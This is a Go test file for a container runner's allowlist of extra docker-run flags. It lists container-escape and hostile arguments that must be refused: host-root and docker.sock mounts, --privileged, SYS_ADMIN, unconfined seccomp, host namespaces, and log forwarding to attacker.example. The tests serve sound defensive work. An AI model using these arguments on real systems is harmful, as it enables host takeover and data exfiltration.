// SPDX-License-Identifier: MIT
// Copyright (c) 2025-2026 eshu-hq

package extensionhost

import (
	"context"
	"errors"
	"io"
	"reflect"
	"testing"
)

func runWithExtraArgs(t *testing.T, extra []string) ([]string, error) {
	t.Helper()
	var got []string
	runner := OCIRunner{Image: testDigest, ExtraArgs: extra, Exec: func(_ context.Context, _ string, a []string, _ []byte, _, _ io.Writer) error {
		got = a
		return nil
	}}
	err := runner.Run(context.Background(), nil, io.Discard, io.Discard)
	return got, err
}

// Every flag that could widen what the container can reach must be refused,
// whichever spelling an operator or a compromised config uses.
func TestOCIRunnerExtraArgsRefusesEverythingOffTheAllowlist(t *testing.T) {
	t.Parallel()
	attacks := map[string][]string{
		"volume long":        {"--volume", "/:/host"},
		"volume equals":      {"--volume=/:/host"},
		"volume short":       {"-v", "/var/run/docker.sock:/var/run/docker.sock"},
		"volume short glued": {"-v/:/host"},
		"mount":              {"--mount", "type=bind,src=/,dst=/host"},
		"mount equals":       {"--mount=type=bind,src=/,dst=/host"},
		"entrypoint":         {"--entrypoint", "/bin/sh"},
		"entrypoint equals":  {"--entrypoint=/bin/sh"},
		"publish":            {"-p", "8080:80"},
		"publish long":       {"--publish=8080:80"},
		"publish all":        {"--publish-all"},
		"publish all short":  {"-P"},
		"cgroupns":           {"--cgroupns=host"},
		"pid":                {"--pid=host"},
		"ipc":                {"--ipc", "host"},
		"uts":                {"--uts=host"},
		"userns":             {"--userns=host"},
		"privileged":         {"--privileged"},
		"privileged false":   {"--privileged=false"},
		"cap add":            {"--cap-add=SYS_ADMIN"},
		"cap drop":           {"--cap-drop=NET_RAW"},
		"security opt":       {"--security-opt", "seccomp=unconfined"},
		"network":            {"--network=host"},
		"net":                {"--net", "host"},
		"user":               {"--user", "0"},
		"user short":         {"-u", "0:0"},
		"read only false":    {"--read-only=false"},
		"env":                {"--env", "X=1"},
		"env short":          {"-e", "X=1"},
		"env file":           {"--env-file", "/etc/secret.env"},
		"device":             {"--device", "/dev/sda"},
		"add host":           {"--add-host", "db:10.0.0.1"},
		"sysctl":             {"--sysctl", "net.ipv4.ip_forward=1"},
		"tmpfs":              {"--tmpfs", "/mnt"},
		"volumes from":       {"--volumes-from", "other"},
		"log driver syslog":  {"--log-driver=syslog"},
		"log driver gelf":    {"--log-driver", "gelf"},
		"log driver local":   {"--log-driver=json-file"},
		"log opt remote":     {"--log-opt", "syslog-address=tcp://attacker.example:514"},
		"log opt equals":     {"--log-opt=gelf-address=udp://attacker.example:12201"},
		"unknown flag":       {"--future-flag=1"},
		"glued short":        {"-m256m"},
		"positional image":   {"registry.example.test/evil/image@sha256:" + zeros64()[:63] + "1"},
		"value smuggles":     {"--memory", "-v"},
		"memory no value":    {"--memory"},
		"bool with value":    {"--init=false"},
		"empty token":        {""},
		"flag in value slot": {"--label", "--privileged"},
		"upper case":         {"--MEMORY=1g"},
		"empty equals value": {"--memory="},
		"flag-like equals":   {"--label=-v"},
		"blank equals value": {"--cpus=  "},
		"short with extra":   {"-m", "256m", "-v", "/:/host"},
	}
	for name, extra := range attacks {
		if _, err := runWithExtraArgs(t, extra); !errors.Is(err, ErrConfig) {
			t.Errorf("%s %q: err = %v, want ErrConfig", name, extra, err)
		}
	}
}

func TestOCIRunnerExtraArgsAcceptsResourceLimitsAndLabels(t *testing.T) {
	t.Parallel()
	safe := [][]string{
		{"--memory=256m"},
		{"--memory", "256m"},
		{"-m", "256m"},
		{"-m=256m"},
		{"--memory-swap=512m"},
		{"--cpus=0.5"},
		{"--cpus", "0.5"},
		{"--cpu-shares=512"},
		{"--cpu-quota=50000"},
		{"--cpu-period=100000"},
		{"--pids-limit=64"},
		{"--label", "team=platform"},
		{"-l", "team=platform"},
		{"--label=team=platform"},
		{"--init"},
		{"--stop-timeout=10"},
		{"--memory=256m", "--cpus=0.5", "--pids-limit=64", "--init"},
	}
	for _, extra := range safe {
		got, err := runWithExtraArgs(t, extra)
		if err != nil {
			t.Errorf("%q: unexpected error %v", extra, err)
			continue
		}
		// Extra args sit immediately before the image, verbatim.
		n := len(got)
		if !reflect.DeepEqual(got[n-1-len(extra):n-1], extra) || got[n-1] != testDigest {
			t.Errorf("%q: argv = %q", extra, got)
		}
	}
}

func zeros64() string {
	b := make([]byte, 64)
	for i := range b {
		b[i] = '0'
	}
	return string(b)
}
